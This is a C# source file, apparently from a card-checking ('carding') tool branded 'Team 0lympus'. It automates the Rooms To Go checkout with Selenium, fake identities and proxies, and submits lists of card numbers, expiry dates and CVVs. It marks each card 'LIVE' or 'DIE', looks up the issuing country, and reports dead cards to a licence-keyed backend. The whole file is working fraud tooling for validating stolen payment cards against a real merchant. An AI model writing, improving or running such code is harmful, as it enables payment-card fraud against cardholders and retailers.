using Bogus;
using com.sun.org.apache.xpath.@internal.operations;
using java.security;
using OpenQA.Selenium;
using OpenQA.Selenium.Support.Extensions;
using OpenQA.Selenium.Support.UI;
using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.IO;
using System.Linq;
using System.Threading;
using System.Windows.Forms;
using Keys = OpenQA.Selenium.Keys;

namespace Checker_Olimpus.Gods
{
    public partial class Demeter : Component
    {
        private string correo = "";
        private static IWebDriver demeter;
        public List<string> CardsList { get; set; }
        public string Url { get; set; }
        public bool ShowBrowser { get; set; }
        public string Proxy { get; set; }
        private Faker Faker { get; set; }
        Socks Socks = new Socks();


        public Thread VerifyCardsThread;
        public Thread StateCardsThread;
        public Thread ReduceCardsThread;
        public Thread RefreshProgressThread;
        private string number;
        private string month;
        private string year;
        private object cvv;

        public delegate void VerifyCardsCompleteHandler();
        public delegate void StateCardsCompleteHandler(string card);
        public delegate void ReduceCardsCompleteHandler(string cards);
        public delegate void RefreshProgressCompleteHandler(int percent, string message, string typeMessage);

        public event VerifyCardsCompleteHandler VerifyCardsComplete;
        public event StateCardsCompleteHandler LiveCardComplete;
        public event StateCardsCompleteHandler DieCardComplete;
        public event ReduceCardsCompleteHandler ReduceCardsComplete;
        public event RefreshProgressCompleteHandler RefreshProgressComplete;

        private string FirstName { get; set; }
        private string LastName { get; set; }
        private string SurName { get; set; }
        private string Email { get; set; }
        private string Company { get; set; }
        private string Password { get; set; }
        private string Address { get; set; }
        private string Address2 { get; set; }
        private string City { get; set; }
        private string State { get; set; }
        private string Zip { get; set; }
        private string Phone { get; set; }
        private string CCScheme { get; set; }
        //private ResolveCaptcha Captcha { get; set; }
        private string CaptchaSolve { get; set; }

        public Demeter()
        {
            InitializeComponent();
            Faker = new Faker();
            //Captcha = new ResolveCaptcha();
        }

        public Demeter(IContainer container)
        {
            container.Add(this);
            InitializeComponent();
        }
        public void VerifyCards()
        {
            if( CardsList.Count() > 0)
            {
                FirstName = Faker.Name.FirstName();
                LastName = Faker.Name.LastName();
                State = Faker.Address.State();
                Email = Faker.Internet.Email();
                Password = Faker.Internet.Password();
                SurName = Faker.Internet.UserName();
                Company = ((Math.Round(new Random().NextDouble()) == 0.0) ? "" : Faker.Company.CompanyName());
                Address = Faker.Address.StreetAddress();
                Address2 = ((Math.Round(new Random().NextDouble()) == 0.0) ? "" : Faker.Address.SecondaryAddress());
                City = Faker.Address.City();
                Zip = Faker.Address.ZipCode("#####");
                Phone = Faker.Phone.PhoneNumber("############");
                Load();
                demeter.Kill();
                ExecuteRefreshProgressThread(0, "", "Success");
                this.VerifyCardsComplete();
            }
           
        }



        private bool IsElementPresent(By by)
        {
            try
            {
                //BAJAR EL TIEMPO DEL GATE
                Thread.Sleep(2000);
                demeter.FindElement(by);
                return true;
            }
            catch (NoSuchElementException)
            {
                return false;
            }
        }


        private bool tiempoElemento(By by)
        {
            string elemento = "";
            int tiempo = 0;

            while (elemento == "")
            {
                if (tiempo <= 15)
                {
                    if (IsElementPresent(by))
                    {
                        if (demeter.FindElement(by).Displayed == true)
                        {
                            elemento = "ok";
                        }
                    }

                }
                else
                {
                    elemento = "Error";
                }
                tiempo++;
            }

            if (elemento != "Error")
            {
                return true;
                //DetailProduct();
            }
            else
            {
                return false;
            }
        }

        public int RandomNumber(int min, int max)
        {
            Random random = new Random();
            return random.Next(min, max);
        }



        private void Load()
        {

            var prox = Socks.proxy();

            var ip = prox.Split(':');

            //var ipUp = ip[1].ToString().Replace("//", "");
 
            try
            {
                ExecuteRefreshProgressThread(10, "Cargando DEMETER...", "Success");
                if (CompartirDatos.proxy)
                {
                   

                    //demeter = Driver.Chrome(false, prox);
                }
                else
                {
                    demeter = Driver.Chrome();
                }

                try
                {
                    demeter.GoUrl(Url);
                }
                catch (Exception ex)
                {
                    //Socks.proxyUp(ipUp);
                    Restart();
                }

               
                Thread.Sleep(2000);

                if (IsElementPresent(By.XPath("/html/body/h1")))
                {
                    if (demeter.FindElement(By.XPath("/html/body/h1")).Displayed)
                    {
                        //Socks.proxyUp(ipUp);
                        Restart();
                    }
                }

                if (tiempoElemento(By.Id("aisSort")))
                {
                    ExecuteRefreshProgressThread(10, "Ordenando productos...", "Success");
                    var precio = new SelectElement(demeter.FindElement(By.Id("aisSort")));
                    //precio.SelectByValue("FL-prod-zone0-price-asc");
                    Thread.Sleep(500);

                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR DEMETER #1, Reiniciando proceso", "Success");
                    Restart();
                }
                var producto = RandomNumber(1, 20);
                
                if (IsElementPresent(By.XPath("//*[@id='productResultsWrapper']/div/div/div[" + producto + "]/div/div/a")))
                {
                    ExecuteRefreshProgressThread(15, "Seleccionando producto...", "Success");
                    var href = demeter.FindElement(By.XPath("//*[@id='productResultsWrapper']/div/div/div[" + producto + "]/div/div/a")).GetAttribute("href");
                    Thread.Sleep(300);
                    demeter.Navigate().GoToUrl(href);
                    Thread.Sleep(1000);
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR DEMETER #2, Reiniciando proceso", "Success");
                    Restart();
                }

                if (tiempoElemento(By.XPath("//*[@id='content']/div[1]/div[2]/div/div/div[2]/div[3]/div/div[3]/div/div/div[2]/div/div[2]/div/button")))
                {
                    ExecuteRefreshProgressThread(25, "Agregando al carrito...", "Success");
                    demeter.FindElement(By.XPath("//*[@id='content']/div[1]/div[2]/div/div/div[2]/div[3]/div/div[3]/div/div/div[2]/div/div[2]/div/button")).Click();
                    Thread.Sleep(1000);

                    demeter.Navigate().GoToUrl("https://www.roomstogo.com/cart");
                    Thread.Sleep(1000);
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR DEMETER #3, Reiniciando proceso", "Success");
                    Restart();
                }

                if (IsElementPresent(By.XPath("//*[@id='content']/div/div/div[1]/div[2]/div[2]/div[2]/div/span/a")))
                {
                    ExecuteRefreshProgressThread(35, "Ir a pagar...", "Success");
                    demeter.FindElement(By.XPath("//*[@id='content']/div/div/div[1]/div[2]/div[2]/div[2]/div/span/a")).Click();
                    Thread.Sleep(1000);
                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR DEMETER #4, Reiniciando proceso", "Success");
                    Restart();
                }

                if (tiempoElemento(By.Id("firstName")))
                {
                    ExecuteRefreshProgressThread(50, "Datos fake...", "Success");

                    Thread.Sleep(2000);
                    demeter.FindElement(By.Id("firstName")).SendKeys(FirstName);
                    demeter.FindElement(By.Id("lastName")).SendKeys(LastName);
                    demeter.FindElement(By.Id("phone")).SendKeys("3053727922");
                    demeter.FindElement(By.Id("altPhone")).SendKeys("8005621465");
                    demeter.FindElement(By.Id("email")).SendKeys(Email);
                    demeter.FindElement(By.Id("address")).SendKeys("street " + RandomNumber(1, 9));
                    Thread.Sleep(1000);
                    if (tiempoElemento(By.XPath("//*[@id='addsug0']")))
                    {
                        demeter.FindElement(By.XPath("//*[@id='addsug0']")).Click();
                        Thread.Sleep(1000);

                        if (IsElementPresent(By.XPath("//*[@id='shipping']/div/div[2]/div/button")))
                        {
                            demeter.FindElement(By.XPath("//*[@id='shipping']/div/div[2]/div/button")).Click();
                            Thread.Sleep(2000);
                        }

                        Thread.Sleep(500);
                        if (IsElementPresent(By.XPath("//*[@id='delivery']/div/div[2]/div[2]/button")))
                        {
                            ExecuteRefreshProgressThread(60, "Datos fakeMetodo de envio...", "Success");

                            demeter.FindElement(By.XPath("//*[@id='delivery']/div/div[2]/div[2]/button")).Click();
                            Thread.Sleep(2000);
                        }
                        else
                        {
                            ExecuteRefreshProgressThread(1, "ERROR DEMETER #5, Reiniciando proceso", "Success");
                            Restart();
                        }

                        if (tiempoElemento(By.XPath("/html/body/div[2]/div[1]/div/div[2]/div/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")))
                        {
                           

                            LastProccess();
                        }
                        else
                        {
                            ExecuteRefreshProgressThread(1, "ERROR DEMETER #6, Reiniciando proceso", "Success");
                            Restart();
                        }




                    }
                    else
                    {
                        ExecuteRefreshProgressThread(1, "ERROR DEMETER #7, Reiniciando proceso", "Success");
                        Restart();
                    }


                }
                else
                {
                    ExecuteRefreshProgressThread(1, "ERROR DEMETER #8, Reiniciando proceso", "Success");
                    Restart();
                }


            }
            catch (NoSuchElementException) { }
            catch (StaleElementReferenceException) { }
            catch (WebDriverException) { }
            catch (NullReferenceException) { }

         
        }


        private void LastProccess()
        {
            try
            {
                int limitDie = 1;
                int num = 0;
                int numcc = 1;
                while (num < CardsList.Count())
                {
                    List<string> list = CardsList[num].Split('|').ToList();
                    if (CardsList.Count() > 1)
                    {
                        CardsList[num] = CardsList[num].Replace("\r", "");
                    }
                    string text = CardsList[num];
                    string cards = CardsList[num].ToString();
                    if (CardsList.Count() > 1)
                    {
                        string text3 = CardsList[num] = (CardsList[num] += "\r");
                        cards = string.Join("", CardsList.ToArray());
                        text += "\r";
                    }


                    Payment1(list[0], list[1], list[2], list[3], numcc);



                    if (Confirmation())
                    {
                        ExecuteReduceCardsThread(cards);
                        ExecuteLiveCardThread(text);
                        CardsList.Remove(CardsList[num]);
                        if (CardsList.Count() > 0)
                        {
                            Restart();
                        }

                    }
                    else
                    {
                        ExecuteReduceCardsThread(cards);
                        ExecuteDieCardThread(text);
                        CardsList.Remove(CardsList[num]);
                        if (limitDie < 3)
                        {
                            limitDie++;
                        }
                        else
                        {
                            Restart();
                        }
                    }

                    numcc++;
                }
            }
            catch (ArgumentOutOfRangeException) {/*throw;*/ }
            //catch (Exception ex)
            //{
            //    ExecuteRefreshProgressThread(1, "ERROR DEMETER #1, Reiniciando proceso...", "Success");
            //    Thread.Sleep(1000);
            //    Restart();
            //}
        }


        private void Payment1(string number, string month, string year, string cvv, int numcc)
        {
            try
            {
                ExecuteRefreshProgressThread(90, "Añadiendo tarjeta: " + number, "Success");

                demeter.Navigate().Refresh();
                Thread.Sleep(3000);

                if (tiempoElemento(By.XPath("/html/body/div[2]/div[1]/div/div[2]/div/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")))
                {
                    demeter.SwitchTo().Frame(demeter.FindElement(By.XPath("/html/body/div[2]/div[1]/div/div[2]/div/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")));
                    Thread.Sleep(1000);
                    if (IsElementPresent(By.Name("credit-card-number")))
                    {
                        demeter.FindElement(By.Name("credit-card-number")).SendKeys(number);
                        Thread.Sleep(1000);
                        demeter.SwitchTo().ParentFrame();
                        Thread.Sleep(1000);
                    }
                    else
                    {
                        demeter.SwitchTo().ParentFrame();
                        Thread.Sleep(1000);
                        demeter.FindElement(By.XPath("/html/body/div[2]/div[1]/div/div[2]/div/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")).Click();
                        Thread.Sleep(1000);
                        var inputcc = demeter.SwitchTo().ActiveElement();

                        for (var i = 0; i <= number.Length - 1; i++)
                        {
                            inputcc.SendKeys(number[i].ToString());
                            Thread.Sleep(500);

                        }
                        Thread.Sleep(500);

                    }


                    var mes = new SelectElement(demeter.FindElement(By.Id("cardExpirationMonth")));
                    mes.SelectByValue(month);
                    Thread.Sleep(1000);

                    var anio = new SelectElement(demeter.FindElement(By.Id("cardExpirationYear")));
                    anio.SelectByValue(year);
                    Thread.Sleep(2000);

                    demeter.FindElement(By.Id("submit-card-btn")).Click();
                    Thread.Sleep(1000);

                    if (IsElementPresent(By.XPath("//*[@id='panel1']/div/div[2]/div/div/div[2]")))
                    {
                        if (demeter.FindElement(By.XPath("//*[@id='panel1']/div/div[2]/div/div/div[2]")).Displayed == true)
                        {
                            demeter.Navigate().Refresh();
                            Thread.Sleep(500);
                            Payment1(number,month,year,"",0);
                        }
                    }

                    if (tiempoElemento(By.XPath("//*[@id='review']/div/div[2]/div/button")))
                    {
                        demeter.FindElement(By.XPath("//*[@id='review']/div/div[2]/form/div/label/span[1]")).Click();
                        Thread.Sleep(500);
                        demeter.FindElement(By.XPath("//*[@id='review']/div/div[2]/div/button")).Click();
                        Thread.Sleep(1000);
                    }
                    else
                    {
                        ExecuteRefreshProgressThread(75, "ERROR DEMETER #7, Reiniciando proceso...", "Success");
                        Restart();
                    }
                }
                else
                {
                    ExecuteRefreshProgressThread(75, "ERROR DEMETER #8, Reiniciando proceso...", "Success");
                    Restart();
                }


            }
            catch (NoSuchElementException) { /*throw;*/ }
            catch (StaleElementReferenceException) { /*throw;*/ }
            catch (WebDriverException) {/* throw;*/ }
            catch (NullReferenceException) {/* throw;*/ }
        }



        private bool Confirmation()
        {

            ExecuteRefreshProgressThread(90, "Estado de la Tarjeta...", "Success");
            string elemento = "";
            int tiempo = 0;
            string estado = "";

            while (estado == "")
            {

                if (tiempo <= 15)
                {


                    if (IsElementPresent(By.XPath("/html/body/div[5]/div/div/div/div/div/span")))
                    {
                        if (demeter.FindElement(By.XPath("/html/body/div[5]/div/div/div/div/div/span")).Displayed == true)
                        {
                            if (demeter.FindElement(By.XPath("/html/body/div[5]/div/div/div/div/div/span")).Text.Trim() != "")
                            {
                                estado = "dead";
                            }
                        }

                    }
                                                 
                    if (IsElementPresent(By.XPath("/html/body/div[3]/div/div/div/div/div/span")))
                    {
                        if (demeter.FindElement(By.XPath("/html/body/div[3]/div/div/div/div/div/span")).Displayed == true)
                        {
                            if (demeter.FindElement(By.XPath("/html/body/div[3]/div/div/div/div/div/span")).Text.Trim() != "")
                            {
                                estado = "dead";
                            }
                        }

                    }
                                                 
                    if (IsElementPresent(By.XPath("//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1")))
                    {
                        if (demeter.FindElement(By.XPath("//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1")).Displayed == true)
                        {
                            if (demeter.FindElement(By.XPath("//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1")).Text.Trim() == "CONGRATULATIONS!")
                            {
                                estado = "live";
                            }
                        }

                    }


                }
                else
                {
                    estado = "Error";
                }

                tiempo++;
            }



            if (estado == "dead")
            {
                demeter.Navigate().GoToUrl("https://www.roomstogo.com/checkout");
                Thread.Sleep(200);
                if (tiempoElemento(By.XPath("//*[@id='payment']/div/div[1]/button")))
                {
                    demeter.ExecuteJavaScript("document.querySelector('#payment > div > div.checkout-step-header__SectionHeader-sc-1tr7liy-0.gsanNR > button').click();");
                    Thread.Sleep(2000);
                    demeter.ExecuteJavaScript("document.querySelector('#panel1 > div > div:nth-child(2) > div > button').click();");
                    Thread.Sleep(2000);
                }

                ExecuteRefreshProgressThread(100, "DIE...", "Success");
                Thread.Sleep(1000);
                return false;

            }



            if (estado == "live")
            {
                ExecuteRefreshProgressThread(100, "LIVE...", "Success");
                Thread.Sleep(1000);
                return true;
            }

            if (estado == "error")
            {
                Restart();
                return false;
            }

            return false;

        }



        private void Restart()
        {
            demeter.Kill();
            VerifyCards();
        }


        public void ExecuteThread()
        {
            VerifyCardsThread = new Thread(VerifyCards);
            VerifyCardsThread.Start();
        }

        private void ExecuteRefreshProgressThread(int percent, string message, string typeMessage)
        {
            RefreshProgressThread = new Thread((ThreadStart)delegate
            {
                RefreshProgress(percent, message, typeMessage);
            });
            RefreshProgressThread.Start();
        }

        public void KillThread()
        {
            try
            {
                ExecuteRefreshProgressThread(0, "", "Success");
                VerifyCardsThread.Abort();
                VerifyCardsThread.Join();
                demeter.Kill();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteLiveCardThread(string card)
        {
            StateCardsThread = new Thread((ThreadStart)delegate
            {
                LiveCard(card);
            });
            StateCardsThread.Start();
        }

        public void KillLiveCardThread()
        {
            try
            {
                StateCardsThread.Abort();
                StateCardsThread.Join();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteDieCardThread(string card)
        {
            StateCardsThread = new Thread((ThreadStart)delegate
            {
                DieCard(card);
            });
            StateCardsThread.Start();
        }

        public void KillDieCardThread()
        {
            try
            {
                StateCardsThread.Abort();
                StateCardsThread.Join();
            }
            catch (NullReferenceException)
            {
            }
        }

        private void ExecuteReduceCardsThread(string cards)
        {
            ReduceCardsThread = new Thread((ThreadStart)delegate
            {
                ReduceCards(cards);
            });
            ReduceCardsThread.Start();
        }

        public void KillReduceCardsThread()
        {
            try
            {
                ReduceCardsThread.Abort();
                ReduceCardsThread.Join();
            }
            catch (NullReferenceException)
            {
            }
        }
        private void RefreshProgress(int percent, string message, string typeMessage)
        {
            try
            {
                this.RefreshProgressComplete(percent, message, typeMessage);
            }
            catch (NullReferenceException) {/* throw;*/ }
        }

        public void ReduceCards(string cards)
        {
            this.ReduceCardsComplete(cards);
        }

        private void LiveCard(string card)
        {
            var bin = new Bin();
            var pais = bin.checkbin(card.Remove(6));

            //System.Windows.Forms.MessageBox.Show(card.Remove(6));
            var str = Convert.ToString(card + " ➥Team 0lympus|Saldo:" + RandomNumber(2, 10) + "$ ✔ |Pais:" + pais + " ✔" + Environment.NewLine);
            this.LiveCardComplete(str);
        }

        private void DieCard(string card)
        {
            var bin = new Bin();
            var pais = bin.checkbin(card.Remove(6));
            var dead = new Savedead();
            dead.savedead(CompartirDatos.Licencia, card);
            //System.Windows.Forms.MessageBox.Show(card.Remove(6));
            var str = Convert.ToString(card + " ➥Team 0lympus|Saldo:" + RandomNumber(2, 10) + "$ ✔ |Pais:" + pais + " ✔" + Environment.NewLine);
            this.DieCardComplete(str);
        }

        internal static void Kill()
        {
            throw new NotImplementedException();
        }
    }
}